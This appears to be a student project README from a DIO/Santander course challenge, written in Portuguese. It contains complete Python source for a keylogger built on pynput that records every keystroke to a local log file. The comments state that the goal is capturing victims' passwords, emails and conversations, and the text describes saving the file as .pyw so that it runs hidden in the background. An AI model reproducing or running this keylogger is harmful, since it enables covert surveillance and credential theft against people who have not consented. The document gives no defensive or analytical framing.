# DESAFIO-FINAL-DIO-SANTANDER
Nesse desafio, criamos um keylogger, para captura de teclas dos usuarios, e fazemos o Keylogger rodar em segundo plano


from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,       
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}

#Nessa parte, escolhemos tudo que o nosso Keylogger ira ignorar do usuario, deixando somente a captacao das teclas, a fim de obter informacoes de senhas, emails, conversas e etc.

def on_press(key):
    try: 
        # se for uma tecla "normal" (letra, número, símbolo)
        with open ("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)   

            #Agora, definimos todos os parametros para que as mensagens venham de forma correta para nos, considerando as teclas enter, tab, barra de espaco, e esc.

    except AttributeError:
        with open ("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass    
            else:
                f.write(f"[{key}] ")
                
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()                 


    # Esse ultimo comando e o responsavel por fazer a "escuta" das teclas, permitindo que tenhamos acesso total

    O arquivo foi salvo como pyw, com o objetivo de rodar em segundo plano, assim, evitando que a pessoa atacada consiga perceber as acoes do malware.

    
